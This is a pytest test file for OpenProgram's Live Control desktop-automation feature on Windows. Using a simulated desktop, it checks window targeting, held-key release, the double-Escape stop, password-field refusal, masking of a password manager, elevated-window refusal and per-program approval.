"""Live Control on Windows with a simulated desktop: nothing here reads the screen or sends input."""
from __future__ import annotations

import asyncio
import io
from types import SimpleNamespace

import pytest

from openprogram.programs.applications.live_control import (
    executor as executor_module,
    host,
    killswitch as killswitch_module,
    own_page,
    session as session_module,
    windows_desktop,
    windows_executor,
)
from openprogram.programs.applications.live_control.commands import parse_line
from openprogram.programs.applications.live_control.elements import ElementTracker
from openprogram.programs.applications.live_control.frames import Frame, crop_jpeg, diff_box
from openprogram.programs.applications.live_control.killswitch import KillSwitch, PhysicalInputMonitor
from openprogram.programs.applications.live_control.planner import system_prompt_for_mode
from openprogram.programs.applications.live_control.programs import Program, ProgramApprovals
from openprogram.programs.applications.live_control.safety import SafetyGate
from openprogram.programs.applications.live_control.session import LiveControlError, LiveControlSession
from openprogram.programs.applications.live_control.windows_input import HeldScreen, InputEnded
from openprogram.programs.tools.computer_use.computer_use.desktop.cross_platform.tree import Node
from openprogram.programs.tools.computer_use.computer_use.desktop.macos import event_hub
from openprogram.programs.tools.computer_use.computer_use.desktop.windows import input_events
from openprogram.programs.tools.computer_use.computer_use.desktop.windows.screen import (
    BUTTON_FLAGS,
    Image,
    TopWindow,
    WindowsScreen,
)
from openprogram.programs.tools.computer_use.computer_use.routing import locks

NOTEPAD, BROWSER, VAULT, ELEVATED, BAR, OVERLAY, TASKBAR = 11, 12, 13, 14, 15, 16, 17
PROGRAMS = {
    101: (r"C:\Windows\notepad.exe", "Notepad", 0x2000),
    102: (r"C:\Programs\chrome.exe", "Google Chrome", 0x2000),
    103: (r"C:\Programs\KeePassXC.exe", "KeePassXC", 0x2000),
    104: (r"C:\Windows\System32\Taskmgr.exe", "Task Manager", 0x3000),
    105: (r"C:\Programs\OpenProgram.exe", "OpenProgram", 0x2000),
    107: (r"C:\Windows\explorer.exe", "Windows Explorer", 0x2000),
}


class Desktop:
    """Two displays, the second left of the first, with one window for each case. Front to back."""

    def __init__(self) -> None:
        self.front = NOTEPAD
        self.sent: list[tuple] = []
        self.on_send = None
        self.held_by = ""
        self.password = False
        self.forward: list[int] = []
        self.titles: dict[int, str] = {}
        self.addresses: dict[int, list[str]] = {}
        self.shown = [
            TopWindow(OVERLAY, 105, (0, 0, 2560, 1440), click_through=True),
            TopWindow(BAR, 105, (800, 1200, 900, 200), excluded=True),
            TopWindow(TASKBAR, 107, (0, 1400, 2560, 40)),
            TopWindow(NOTEPAD, 101, (100, 100, 800, 600)),
            TopWindow(BROWSER, 102, (900, 100, 1200, 1250)),
            TopWindow(VAULT, 103, (-1900, 0, 600, 600)),
            TopWindow(ELEVATED, 104, (-1000, 0, 600, 600)),
        ]

    # What WindowsScreen asks of the system.
    def monitors(self):
        return [(r"\\.\DISPLAY1", (0, 0, 2560, 1440), True), (r"\\.\DISPLAY2", (-1920, 0, 1920, 1080), False)]

    def virtual_screen(self):
        return -1920, 0, 4480, 1440

    def windows(self):
        return self.shown

    def root_at(self, point):
        return next((w.hwnd for w in self.shown if not w.click_through and w.rect[0] <= point[0] < w.rect[0] + w.rect[2]
                     and w.rect[1] <= point[1] < w.rect[1] + w.rect[3]), 0)

    def foreground(self):
        return self.front

    def window_pid(self, hwnd):
        return next(w.pid for w in self.shown if w.hwnd == hwnd)

    def exe(self, pid):
        return PROGRAMS.get(pid, ("", "", 0))[0]

    def start_menu_app(self, pid, _exe):
        return PROGRAMS.get(pid, ("", "", 0))[1], ""

    def integrity(self, pid):
        return PROGRAMS.get(pid, ("", "", 0x2000))[2]

    def described(self, hwnd):
        return ("Shell_TrayWnd" if hwnd == TASKBAR else "Window"), self.titles.get(hwnd, f"window {hwnd}"), False

    def bring_forward(self, hwnd):
        self.forward.append(hwnd)
        self.front = hwnd

    def exclude_from_capture(self, _hwnd):
        return True

    def grab(self, _left, _top, _width, _height, out_width, out_height):
        return Image(out_width, out_height, b"\xff" * (out_width * out_height * 4))

    def cursor(self):
        return 5, 5

    def vk_scan(self, char):
        return ord(char.upper())

    def desktop_available(self):
        return not self.held_by

    def uac_prompt(self):
        return self.held_by == "uac"

    def focus_is_password(self):
        return self.password

    def send(self, events):
        self.sent.extend(events)
        if self.on_send is not None:
            self.on_send()


class Computer:
    """The window driver: what it was asked to do."""

    def __init__(self) -> None:
        self.calls: list[tuple] = []
        self.real_input = {BROWSER}
        self.password_in: set[int] = set()
        self.presses = True

    def app_key(self, query):
        return f"app-{query}"

    def needs_front(self, hwnd, verb, chord=""):
        return verb != "scroll" and (hwnd in self.real_input or "+" in chord)

    def focus_is_password(self, hwnd):
        return hwnd in self.password_in

    def press_element(self, element):
        self.calls.append(("press_element", element))
        return self.presses

    def __getattr__(self, name):
        return lambda *args: self.calls.append((name, *args))


@pytest.fixture
def desk(monkeypatch, tmp_path):
    monkeypatch.setattr(host, "system", lambda: "win32")
    monkeypatch.setattr(locks, "_root", lambda: tmp_path / "locks")
    desktop = Desktop()
    screen = WindowsScreen(desktop)
    computer = Computer()
    monkeypatch.setattr(windows_desktop, "screen", lambda: screen)
    monkeypatch.setattr(windows_desktop, "window_frame",
                        lambda hwnd: tuple(map(float, next(w.rect for w in desktop.shown if w.hwnd == hwnd))))
    monkeypatch.setattr(windows_executor, "_computer", lambda: computer)
    # What the browser tells: nothing, unless a test says so.
    monkeypatch.setattr(windows_desktop, "page_addresses", lambda hwnd: desktop.addresses.get(hwnd, []))
    monkeypatch.setattr(own_page, "_kept", {})
    monkeypatch.setattr(windows_executor.time, "sleep", lambda _seconds: None)
    from openprogram.programs.tools.computer_use.computer_use.desktop.windows import screen as screen_module
    monkeypatch.setattr(screen_module.time, "sleep", lambda _seconds: None)
    return SimpleNamespace(system=desktop, screen=screen, computer=computer)


def _executor(desk, mode="background", **options):
    executor = windows_executor.WindowsExecutor(mode=mode, drive_consent=mode == "drive", refused=frozenset(), **options)
    executor._screen = HeldScreen(desk.system)
    executor.notices = []
    executor.on_notice = lambda code, app: executor.notices.append((code, app))
    return executor


def _run(executor, line, frame=None):
    return asyncio.run(executor.execute(parse_line(line), frame))


def _frame(origin=(0.0, 0.0), size=(2560.0, 1440.0), width=1568):
    scale = width / size[0]
    return Frame(jpeg=b"", width=width, height=round(size[1] * scale), ts=0.0, seq=1, origin=origin, scale=scale,
                 logical_size=size)


# -- what is read -----------------------------------------------------------


def test_the_window_in_use_is_the_one_below_the_bar_while_the_user_types_into_the_bar(desk):
    assert windows_desktop.active_window() == NOTEPAD
    desk.system.front = BAR
    assert windows_desktop.active_window() == NOTEPAD
    desk.system.front = TASKBAR
    assert windows_desktop.active_window() == NOTEPAD


def test_the_picture_is_of_the_display_the_window_in_use_is_on(desk):
    jpeg, width, height, display, origin, scale = windows_desktop.capture()
    assert jpeg.startswith(b"\xff\xd8")
    assert (width, height, display, origin) == (1568, 882, 1, (0.0, 0.0))
    assert scale == pytest.approx(1568 / 2560)
    desk.system.front = ELEVATED
    _, width, _, display, origin, _ = windows_desktop.capture()
    assert (width, display, origin) == (1568, 2, (-1920.0, 0.0))
    assert windows_desktop.capture(display_id=1)[3] == 1


def test_a_picture_shows_the_hints_and_what_lies_under_the_bar_but_no_password_manager(desk):
    from PIL import Image as Pillow

    def shade(jpeg, x, y):
        with Pillow.open(io.BytesIO(jpeg)) as image:
            return image.convert("L").getpixel((x, y))

    main = windows_desktop.capture(display_id=1)[0]
    assert shade(main, 20, 20) > 200                                     # below the click-through overlay
    assert shade(main, int(900 * 1568 / 2560), int(1300 * 1568 / 2560)) > 200  # below the bar
    other = windows_desktop.capture(display_id=2)[0]
    assert shade(other, 100, 100) < 50                                   # KeePassXC is painted black
    assert shade(windows_desktop.capture(display_id=1, refused=frozenset({"notepad"}))[0], 200, 200) < 50


def test_a_browser_that_shows_openprogram_counts_as_openprogram(desk):
    """Without the App the page is the bar: a click there answers a question, and no step goes into it."""
    desk.system.front = BROWSER
    assert windows_desktop.active_window() == BROWSER and not host.own_window_at((1000, 200))
    desk.system.titles[BROWSER] = "OpenProgram and 3 more pages - Personal - Microsoft\u200b Edge"
    assert host.own_window_at((1000, 200)) and host.own_window_in_front()
    assert not host.own_window_at((200, 200))
    assert windows_desktop.active_window() == NOTEPAD
    executor = _executor(desk)
    assert _run(executor, 'type "x"').ok and desk.computer.calls[-1] == ("type_into", NOTEPAD, "x")


@pytest.mark.parametrize(("title", "shown"), [
    ("OpenProgram", True), ("OpenProgram - Google Chrome", True), ("OpenProgram \u2014 Mozilla Firefox", True),
    ("OpenProgram \u548c\u53e6\u5916 3 \u4e2a\u9875\u9762 - \u4e2a\u4eba - Microsoft Edge", True),
    ("OpenProgram/README.md at main - Google Chrome", False), ("GitHub - OpenProgram - Google Chrome", False),
])
def test_the_page_can_only_be_one_whose_title_fits(monkeypatch, title, shown):
    monkeypatch.setattr(own_page, "_kept", {})
    assert own_page.shows(1, title, ("chrome", "Google Chrome"), lambda: []) is shown
    assert not own_page.shows(2, title, ("notepad", "Notepad"), lambda: [])


def test_a_page_of_another_site_with_the_same_title_is_not_openprogram(desk, monkeypatch):
    desk.system.titles[BROWSER] = "OpenProgram - Docs - Google Chrome"
    desk.system.addresses[BROWSER] = ["https://docs.example.com/openprogram"]
    assert not host.own_window_at((1000, 200))
    assert _run(_executor(desk), "click 1000 200").ok and desk.computer.calls[-1][:2] == ("click_point", BROWSER)
    # The same tab goes to OpenProgram, whose page can have the same title.
    monkeypatch.setattr(own_page, "_kept", {})
    desk.system.addresses[BROWSER] = ["127.0.0.1:18100/chat"]
    assert host.own_window_at((1000, 200))


@pytest.mark.parametrize(("address", "own"), [
    ("http://127.0.0.1:18100/chat", True), ("127.0.0.1:18100/s/abc?x=1", True), ("localhost:18200", True),
    ("http://[::1]:18100/", True), ("[::1]:18100/chat", True), ("https://box.tail1.ts.net/chat", True),
    ("192.168.1.20:18100/chat", True), ("https://127.0.0.1.example.com/", False), ("openprogram.example/docs", False),
    ("https://openprogram.example/?next=http://127.0.0.1:18100", False), ("file:///C:/OpenProgram.html", False),
    ("user@127.0.0.1", None), ("http://[bad", None), ("weather tomorrow", None), ("openprogram", None), ("", None),
])
def test_an_address_is_compared_by_its_host(monkeypatch, address, own):
    from openprogram.host.machines import here
    monkeypatch.setattr(own_page, "_published_hosts", lambda: {"box.tail1.ts.net"})
    monkeypatch.setattr(own_page, "_own_addresses", (float("-inf"), set()))
    monkeypatch.setattr(here, "own_names", lambda: {"box"})
    monkeypatch.setattr(here, "own_addresses", lambda: {"192.168.1.20"})
    assert own_page.is_own_address(address) is own


def test_the_other_addresses_of_this_worker_are_its_origins_and_its_remote_access(monkeypatch):
    from openprogram.host.security import backend_endpoint, remote_access
    monkeypatch.setattr(remote_access.anywhere, "address", lambda: "https://box.tail1.ts.net")
    monkeypatch.setattr(backend_endpoint, "read_active_web_access",
                        lambda: SimpleNamespace(effective_origins=frozenset({"https://op.example.com:8443"})))
    assert own_page._published_hosts() == {"box.tail1.ts.net", "op.example.com"}


def test_a_window_is_asked_for_its_address_once_for_the_questions_of_one_step(monkeypatch):
    monkeypatch.setattr(own_page, "_kept", {})
    asked = []

    def addresses():
        asked.append(1)
        return ["https://example.com/"]

    for _ in range(3):
        assert not own_page.shows(1, "OpenProgram", ("chrome", "Google Chrome"), addresses)
    assert len(asked) == 1
    assert not own_page.shows(1, "Mail", ("chrome", "Google Chrome"), addresses) and len(asked) == 1


def test_windows_reads_the_page_first_and_the_address_bar_when_the_page_is_closed_to_it(monkeypatch):
    from openprogram.programs.tools.computer_use.computer_use.desktop.windows import controls, win32
    values = {50030: ["http://127.0.0.1:18100/chat"], 50004: ["127.0.0.1:18100/chat"]}
    asked = []

    class Automation:
        def ElementFromHandle(self, _hwnd):
            return self

        def CreateCacheRequest(self):
            return SimpleNamespace(AddProperty=lambda _number: None)

        def CreatePropertyCondition(self, _property, value):
            return value

        def CreateAndCondition(self, kind, _shown):
            return kind

        def FindAllBuildCache(self, _scope, kind, _request):
            asked.append(kind)
            found = [SimpleNamespace(GetCachedPropertyValue=lambda _property, value=value: value) for value in values[kind]]
            return SimpleNamespace(Length=len(found), GetElement=found.__getitem__)

        def FindFirstBuildCache(self, scope, kind, request):
            found = self.FindAllBuildCache(scope, kind, request)
            return found.GetElement(0) if found.Length else None

    monkeypatch.setattr(win32, "_uia", lambda: (Automation(), None))
    assert controls.page_addresses(1) == values[50030] and asked == [50030]
    values[50030] = ["chrome://bookmarks-side-panel/", "https://example.com/"]
    assert controls.page_addresses(1) == ["https://example.com/"]
    for closed in ([""], []):
        values[50030] = closed
        assert controls.page_addresses(1) == values[50004]
    values[50004] = []
    assert controls.page_addresses(1) == []


# -- keys that stay down ----------------------------------------------------


@pytest.fixture
def clock(monkeypatch):
    now = [1000.0]
    # The executor's clock alone: the event loop goes on with the real one.
    monkeypatch.setattr(executor_module, "time", SimpleNamespace(monotonic=lambda: now[0], time=lambda: now[0]))
    return now


def _held_after(desk, clock, *steps, mode="drive"):
    """Carry out ``(line, seconds that pass before it)`` in one session; the results and the executor."""
    executor = _executor(desk, mode)
    ended = []
    executor.on_holds_ended = lambda: ended.append(1)

    async def session():
        results = []
        for line, seconds in steps:
            clock[0] += seconds
            executor._check_holds()
            results.append(await executor.execute(parse_line(line), None))
        return results

    return asyncio.run(session()), executor, ended


def test_a_key_held_without_a_step_is_let_go_and_the_next_step_says_so(desk, clock):
    results, executor, ended = _held_after(
        desk, clock, ("hold shift", 0), ("click 200 200", executor_module.HOLD_IDLE_SECONDS + 1), ("click 200 200", 1))
    keys = [event for event in desk.system.sent if event[0] == "key"]
    assert keys == [("key", 0x10, False), ("key", 0x10, True)]
    assert ended == [1] and executor.notices == [("hold_ended", "shift")]
    assert executor._held_stack is None, "the computer is free for others again"
    assert not results[1].ok and results[1].error.startswith("hold_ended: shift")
    assert results[2].ok, "it is said once"


def test_steps_keep_a_key_down_but_not_for_ever(desk, clock):
    steps = [("hold shift", 0)] + [("click 200 200", 20)] * 14
    results, executor, _ended = _held_after(desk, clock, *steps)
    assert all(result.ok for result in results) and executor.held == {"shift"}
    results, executor, _ended = _held_after(desk, clock, *steps, ("click 200 200", 21))
    assert not results[-1].ok and not executor.held


@pytest.mark.parametrize("line", ["hold shift", "release shift"])
def test_holding_the_key_again_or_letting_it_go_needs_no_warning(desk, clock, line):
    results, executor, _ended = _held_after(desk, clock, ("hold shift", 0), (line, 60), ("click 200 200", 1))
    assert all(result.ok for result in results)


def test_a_mouse_button_is_let_go_too_and_without_a_step_coming(desk, monkeypatch):
    monkeypatch.setattr(executor_module, "HOLD_IDLE_SECONDS", 0.01)
    executor = _executor(desk, "drive")

    async def session():
        assert (await executor.execute(parse_line("move 200 200"), None)).ok
        desk.system.cursor = lambda: (200, 200)
        assert (await executor.execute(parse_line("hold mouse"), None)).ok
        await _until(lambda: not executor.held)

    asyncio.run(session())
    down, up = BUTTON_FLAGS["left"]
    assert [event[1] for event in desk.system.sent if event[1] in (down, up)] == [down, up]
    assert executor.notices == [("hold_ended", "mouse")]


def test_a_step_that_is_being_sent_ends_before_its_key_is_let_go(desk, clock):
    executor = _executor(desk, "drive")

    async def session():
        await executor.execute(parse_line("hold shift"), None)
        clock[0] += 60
        executor._sending = 1
        executor._check_holds()
        assert executor.held == {"shift"} and executor._hold_check is not None
        executor._sending = 0
        executor._check_holds()
        assert not executor.held and executor._hold_check is None

    asyncio.run(session())


def test_a_question_that_outlasts_the_key_ends_the_step(desk, rules, clock):
    executor = _executor(desk, "drive")
    executor.programs = ProgramApprovals()
    late = [0.0]

    async def ask(program):
        clock[0] += late[0]
        executor._check_holds()
        executor.programs.answer(program, True)
        return True

    async def session():
        executor.ask_program = ask
        assert (await executor.execute(parse_line("hold shift"), None)).ok
        late[0] = 45.0
        return await executor.execute(parse_line("click 1000 200"), None)

    result = asyncio.run(session())
    assert not result.ok and result.error.startswith("hold_ended")
    assert not [event for event in desk.system.sent if event[0] == "mouse"], "no click without the key it was meant with"


def test_a_button_is_not_pressed_where_the_pointer_lies_over_the_bar(desk):
    executor = _executor(desk, "drive")
    desk.system.cursor = lambda: (900, 1250)
    result = _run(executor, "hold mouse")
    assert result.error.startswith("covered") and desk.system.sent == [] and not executor.held


def test_a_locked_screen_and_an_elevation_prompt_are_told_apart(desk):
    assert windows_desktop.screen_held() == ""
    desk.system.held_by = "lock"
    assert "locked" in windows_desktop.screen_held()
    desk.system.held_by = "uac"
    assert "User Account Control" in windows_desktop.screen_held()


def test_support_names_the_windows_version_it_needs():
    assert windows_desktop.support(18363)["available"] is False
    assert "2004" in windows_desktop.support(18363)["reason"]


def test_a_protected_window_in_front_gives_no_elements(desk):
    assert windows_desktop.element_window(None, frozenset()).app_name == "Notepad"
    desk.system.front = VAULT
    assert windows_desktop.element_window(None, frozenset()) is None
    desk.system.front = NOTEPAD
    assert windows_desktop.element_window(None, frozenset({"notepad"})) is None


def test_pictures_are_compared_and_cropped_without_the_macos_frameworks():
    from PIL import Image as Pillow

    def picture(box=None):
        image = Pillow.new("RGB", (640, 360), "white")
        if box:
            image.paste((0, 0, 0), box)
        out = io.BytesIO()
        image.save(out, "JPEG")
        return out.getvalue()

    before, after = picture(), picture((320, 180, 480, 270))
    fraction, rect = diff_box(before, after)
    assert 0.03 < fraction < 0.12
    assert rect[0] <= 320 and rect[1] <= 180 and rect[2] >= 480 and rect[3] >= 270
    with Pillow.open(io.BytesIO(crop_jpeg(after, (320, 180, 100, 50)))) as crop:
        assert crop.size == (100, 50)
        assert crop.convert("L").getpixel((50, 25)) < 40


def test_windows_controls_are_numbered_and_checked_again_before_a_click(desk):
    button = (Node(role="button", depth=1, label="Save"), (200.0, 200.0, 100.0, 40.0), "save")
    secret = (Node(role="edit", depth=1, label="PIN", flags=["secure"]), (200.0, 300.0, 100.0, 40.0), "pin")
    live = [button]
    tracker = ElementTracker(
        refused=frozenset(), active_window_fn=lambda _frame, app: windows_desktop.element_window(app, frozenset()),
        read_elements_fn=lambda _pid, _hwnd: [button, secret],
        inspect_element_fn=lambda _element: live[0][:2] if live else None, ocr_fn=lambda *_args: [])
    assert tracker.wait_budget_s > 0.5, "UI Automation needs longer than Accessibility"
    frame = _frame()
    prompt = tracker.get_prompt_elements(frame, timeout_s=5)
    assert 'button "Save"' in prompt and "PIN" not in prompt
    assert tracker.label_at((250.0, 220.0)) == "Save" and tracker.label_at((10.0, 10.0)) == ""
    gate = SafetyGate(None, live=True, windows=True)
    gate.elements = SimpleNamespace(label_at=lambda _point: "Send now")
    assert asyncio.run(gate.assess(parse_line("click 150 135"), frame)).action == "confirm"
    found = tracker.resolve_ref("#1", frame)
    assert found.ok and found.window_id == NOTEPAD and found.screen_point == (250.0, 220.0)
    live[0] = (Node(role="button", depth=1, label="Delete"), (200.0, 200.0, 100.0, 40.0), "save")
    assert tracker.resolve_ref("#1", frame).error == "target_changed"


# -- background -------------------------------------------------------------


def test_a_click_goes_to_the_window_under_the_point_in_physical_pixels_of_its_display(desk):
    executor = _executor(desk)
    result = _run(executor, "click 200 200", _frame())
    assert result.ok, result.error
    name, hwnd, point, button, count, modifiers = desk.computer.calls[-1]
    assert (name, hwnd, button, count, modifiers) == ("click_point", NOTEPAD, "left", 1, "")
    assert point == pytest.approx((200 * 2560 / 1568, 200 * 2560 / 1568))
    # The second display lies left of the first.
    desk.system.shown[-1] = TopWindow(NOTEPAD, 101, (-1000, 0, 600, 600))
    result = _run(executor, "click 1000 200", _frame(origin=(-1920.0, 0.0), size=(1920.0, 1080.0)))
    assert result.ok
    assert desk.computer.calls[-1][2] == pytest.approx((-1920 + 1000 * 1920 / 1568, 200 * 1920 / 1568))
    assert desk.system.sent == [], "background never touches the pointer or the keyboard itself"


def test_text_after_a_click_goes_to_the_window_that_was_clicked(desk):
    executor = _executor(desk)
    desk.computer.real_input.clear()
    assert _run(executor, "click 1000 200").ok
    assert _run(executor, 'type "hello"').ok
    assert desk.computer.calls[-1] == ("type_into", BROWSER, "hello")
    desk.system.front = BROWSER
    assert _run(executor, "press ctrl+l").ok
    assert desk.computer.calls[-1] == ("press_in", BROWSER, "control+l")


def test_a_numbered_control_is_pressed_through_ui_automation(desk):
    executor = _executor(desk)
    found = SimpleNamespace(ok=True, ref="#1", error=None, screen_point=(1000.0, 200.0), window_id=BROWSER,
                            screen_frame=None, label="Search", entry=SimpleNamespace(ax_element="search"))
    executor.elements = SimpleNamespace(resolve_ref=lambda _ref, _frame: found, peek_window=lambda: None)
    result = _run(executor, "click #1")
    assert result.ok and result.via == "uia"
    assert desk.computer.calls == [("press_element", "search")]
    desk.computer.presses = False
    assert _run(executor, "click #1").via == "window"
    assert desk.computer.calls[-1][:2] == ("click_point", BROWSER)


def test_a_window_that_takes_real_input_waits_until_the_user_rests(desk, monkeypatch):
    executor = _executor(desk)
    rests = iter([0.0, 0.1, 5.0])
    executor.quiet_seconds = lambda: next(rests)
    assert _run(executor, "click 1000 200").ok
    clock = iter(range(0, 1000, 2))
    monkeypatch.setattr(windows_executor.time, "monotonic", lambda: next(clock))
    executor.quiet_seconds = lambda: 0.0
    before = len(desk.computer.calls)
    result = _run(executor, "click 1000 200")
    assert not result.ok and result.needs_drive and executor.notices == []
    assert len(desk.computer.calls) == before


@pytest.mark.parametrize(("line", "front", "code", "app"), [
    ("click -1800 100", NOTEPAD, "protected", "KeePassXC"),
    ("click -900 100", NOTEPAD, "elevated", "Task Manager"),
    ('type "x"', ELEVATED, "elevated", "Task Manager"),
    ("click 900 1250", NOTEPAD, "covered", "Google Chrome"),
])
@pytest.mark.parametrize("mode", ["background", "drive"])
def test_steps_that_must_not_or_cannot_be_sent_are_named_to_the_user(desk, mode, line, front, code, app):
    desk.system.front = front
    executor = _executor(desk, mode)
    result = _run(executor, line)
    assert not result.ok and not result.needs_drive
    assert executor.notices == [(code, app)]
    assert desk.system.sent == [] and not desk.computer.calls


@pytest.mark.parametrize("mode", ["background", "drive"])
def test_no_text_goes_into_a_password_field(desk, mode):
    desk.computer.password_in = {NOTEPAD}
    executor = _executor(desk, mode)
    assert "password" in _run(executor, 'type "secret"').error
    assert _run(executor, "click 200 200").ok, "the pointer may leave such a field"
    desk.computer.password_in = set()
    desk.system.password = True
    assert "password" in _run(executor, "press return").error


def test_a_password_field_of_a_page_is_noticed_once_its_window_is_in_front(desk, monkeypatch):
    from openprogram.programs.tools.computer_use.computer_use.desktop.windows import delivery
    desk.computer.type_into = lambda *args: (delivery.check_stopped(), desk.computer.calls.append(args))
    executor = _executor(desk)
    desk.computer.real_input.clear()
    assert _run(executor, "click 1000 200").ok
    desk.computer.real_input = {BROWSER}
    assert _run(executor, 'type "a"').ok
    # Which control of the page has the keyboard shows only when the window has it.
    monkeypatch.setattr(desk.system, "focus_is_password", lambda: True)
    before = len(desk.computer.calls)
    result = _run(executor, 'type "secret"')
    assert "password" in result.error and executor.notices == [("password", "Google Chrome")]
    assert len(desk.computer.calls) == before
    drive = _executor(desk, "drive")
    desk.system.front = BAR
    assert "password" in _run(drive, 'type "secret"').error
    assert desk.system.forward == [NOTEPAD] and desk.system.sent == []


def test_nothing_is_dropped_on_the_bar(desk):
    executor = _executor(desk, "drive")
    result = _run(executor, "drag 200 200 900 1250")
    assert result.error.startswith("covered") and desk.system.sent == []


def test_nothing_is_sent_while_the_screen_is_locked(desk):
    executor = _executor(desk)
    desk.system.held_by = "lock"
    assert "locked" in _run(executor, "click 200 200").error
    assert executor.notices == [("held", "")]


# -- the real pointer and keyboard ------------------------------------------


def test_drive_clicks_with_the_tag_of_live_control_and_types_in_the_window_below_the_bar(desk):
    executor = _executor(desk, "drive")
    assert _run(executor, "click 200 200").ok
    down, up = BUTTON_FLAGS["left"]
    assert [event[1] for event in desk.system.sent if event[0] == "mouse"][-2:] == [down, up]
    desk.system.front = BAR
    assert _run(executor, 'type "a"').ok
    assert desk.system.forward == [NOTEPAD]
    assert desk.system.sent[-2:] == [("unicode", ord("a"), False), ("unicode", ord("a"), True)]
    from openprogram.programs.applications.live_control.windows_input import LIVE_CONTROL_EVENT_TAG, System
    assert System(input_tag=LIVE_CONTROL_EVENT_TAG).input_tag == 0x4F504C43


def test_a_stop_ends_typing_at_once_and_lets_go_of_what_is_held(desk):
    executor = _executor(desk, "drive")
    assert _run(executor, "hold shift").ok
    assert executor._held_stack is not None, "the machine is Live Control's while a key is down"
    desk.system.sent.clear()
    count = 0

    def stop_after_three():
        nonlocal count
        count += 1
        if count == 3:
            desk.system.on_send = None
            executor.release_all()

    desk.system.on_send = stop_after_three
    result = _run(executor, 'type "abcdefgh"')
    assert not result.ok and result.error == "stopped"
    typed = [event for event in desk.system.sent if event[0] == "unicode" and not event[2]]
    assert len(typed) == 3
    assert desk.system.sent[-1] == ("key", 0x10, True), "Shift is released"
    assert executor.held == set() and executor._held_stack is None


def test_a_drag_that_is_stopped_releases_the_button(desk):
    screen = HeldScreen(desk.system)
    token = screen.token()
    sent = 0

    def stop_in_the_middle():
        nonlocal sent
        sent += 1
        if sent == 4:
            screen.release_all()

    desk.system.on_send = stop_in_the_middle
    with pytest.raises(InputEnded), screen.step(token):
        screen.drag((200, 200), (600, 500), 0.2)
    assert desk.system.sent[-1][1] == BUTTON_FLAGS["left"][1]
    with pytest.raises(InputEnded), screen.step(token):
        screen.click((200, 200), "left", 1)


def test_input_that_is_posted_stops_too(monkeypatch):
    from openprogram.programs.tools.computer_use.computer_use.desktop.windows import delivery, win32
    posted = []
    monkeypatch.setattr(win32, "_user32",
                        lambda: SimpleNamespace(PostMessageW=lambda *args: posted.append(args) or 1))
    stopped = [False]
    with delivery.until(lambda: stopped[0]):
        delivery.post(1, 2, 3, 4)
        stopped[0] = True
        with pytest.raises(delivery.InputStopped):
            delivery.post(1, 2, 3, 4)
        delivery.post(1, 5, 0, 0, release=True)
    assert [call[1] for call in posted] == [2, 5]


# -- what the person does ---------------------------------------------------


def test_raw_input_tells_the_persons_hand_from_what_openprogram_sends(monkeypatch):
    now = [100.0]
    monkeypatch.setattr(input_events.send_input, "last_sent", float("-inf"))
    reader = input_events.Reader(clock=lambda: now[0])
    assert reader.mouse(7, 0, 0, 1, 0, 0) == [], "one count is a mouse at rest"
    assert reader.mouse(7, 0, 0, 5, 3, 0) == [(event_hub.MOUSE_MOVED, 0)]
    assert reader.mouse(7, 0, 0x0001, 0, 0, 0) == [(event_hub.LEFT_MOUSE_DOWN, 0)]
    # Sent by OpenProgram, before its tag was ever seen: no device, at the moment something is sent.
    input_events.send_input.last_sent = now[0]
    assert all(tag for _kind, tag in reader.mouse(0, 1, 0x0001, 9, 9, 0))
    assert reader.key(0, 0x41, 0, killswitch_module.LIVE_CONTROL_EVENT_TAG) == [
        (event_hub.KEY_DOWN, killswitch_module.LIVE_CONTROL_EVENT_TAG)]
    # The tag arrives here, so an event without one is the person's.
    assert reader.key(0, 0x41, 0, 0) == [(event_hub.KEY_DOWN, 0)]
    assert reader.key(7, 0x41, 1, 0) == [], "a key that comes up says nothing new"


def test_escape_twice_stops_and_the_five_key_does_not(monkeypatch):
    monkeypatch.setattr(host, "system", lambda: "win32")
    callbacks = []
    monkeypatch.setattr(input_events, "subscribe",
                        lambda _kinds, callback: callbacks.append(callback) or SimpleNamespace(closed=False, close=lambda: None))
    switch = KillSwitch()
    taken = []
    monitor = PhysicalInputMonitor(switch, on_takeover=taken.append, watch_takeover=lambda: True)
    assert monitor.quiet_seconds() == float("inf")
    assert monitor.start()

    def press(vk, at):
        callbacks[0](event_hub.InputEvent(kind=event_hub.KEY_DOWN, point=(0.0, 0.0), flags=0, time=at, keycode=vk))

    press(0x35, 1.0)  # "5": 53, the number Escape has on macOS
    press(0x35, 1.1)
    assert not switch.tripped and taken == ["physical_input", "physical_input"]
    press(input_events.VK_ESCAPE, 2.0)
    press(input_events.VK_ESCAPE, 2.1)
    assert switch.tripped and switch.reason == "double_escape"
    press(input_events.VK_RETURN, 3.0)
    assert monitor._last_confirm_key.keycode in killswitch_module.CONFIRM_KEYCODES


# -- which programs ---------------------------------------------------------


@pytest.fixture
def rules(monkeypatch):
    """The permission rules and settings a session finds, without a configuration file."""
    from openprogram.programs.tools.computer_use.computer_use.providers.window import provider
    from openprogram.runtime.permissions import modes, policy, rule, state
    from openprogram.runtime.permissions.modes import PermissionRules
    from openprogram.state.user import config
    kept = {"tools": {"permission_rules": {"allow": [], "deny": [], "ask": []}}}
    monkeypatch.setattr(modes, "global_default_permission", lambda: "bypass")
    monkeypatch.setattr(state, "permission_state",
                        lambda session: {"mode": "bypass" if session == "in bypass" else "ask", "version": 0})
    monkeypatch.setattr(config, "read_config", lambda: kept)
    monkeypatch.setattr(config, "write_config", lambda cfg: kept.update(cfg))
    monkeypatch.setattr(rule, "load_merged_rules",
                        lambda _session: PermissionRules(**kept["tools"]["permission_rules"]))
    monkeypatch.setattr(rule, "exact_rule_for_call", lambda _tool, call: rule.PermissionRuleValue(
        "computer_use", f"window {PROGRAMS[int(call['app'])][1].lower()}"))

    def match(found, _tool, call, **_options):
        wanted = f"computer_use(window {PROGRAMS[int(call['app'])][1].lower()})"
        return next(((kind, wanted) for kind in ("deny", "ask", "allow") if wanted in getattr(found, kind)), (None, None))

    monkeypatch.setattr(policy, "match_rule", match)
    monkeypatch.setattr(provider, "_allow_any_app_enabled", lambda: kept.get("any_app", False))
    return kept


NOTEPAD_PROGRAM = Program(101, "Notepad", "101", ("notepad",))
CHROME_PROGRAM = Program(102, "Google Chrome", "102", ("chrome",))


def test_a_program_is_asked_about_once_and_rules_answer_first(rules):
    approvals = ProgramApprovals()
    assert approvals.decide(NOTEPAD_PROGRAM) == "ask"
    approvals.answer(NOTEPAD_PROGRAM, True)
    assert approvals.decide(NOTEPAD_PROGRAM) == "allow"
    assert ProgramApprovals().decide(NOTEPAD_PROGRAM) == "ask", "Allow ends with the session"
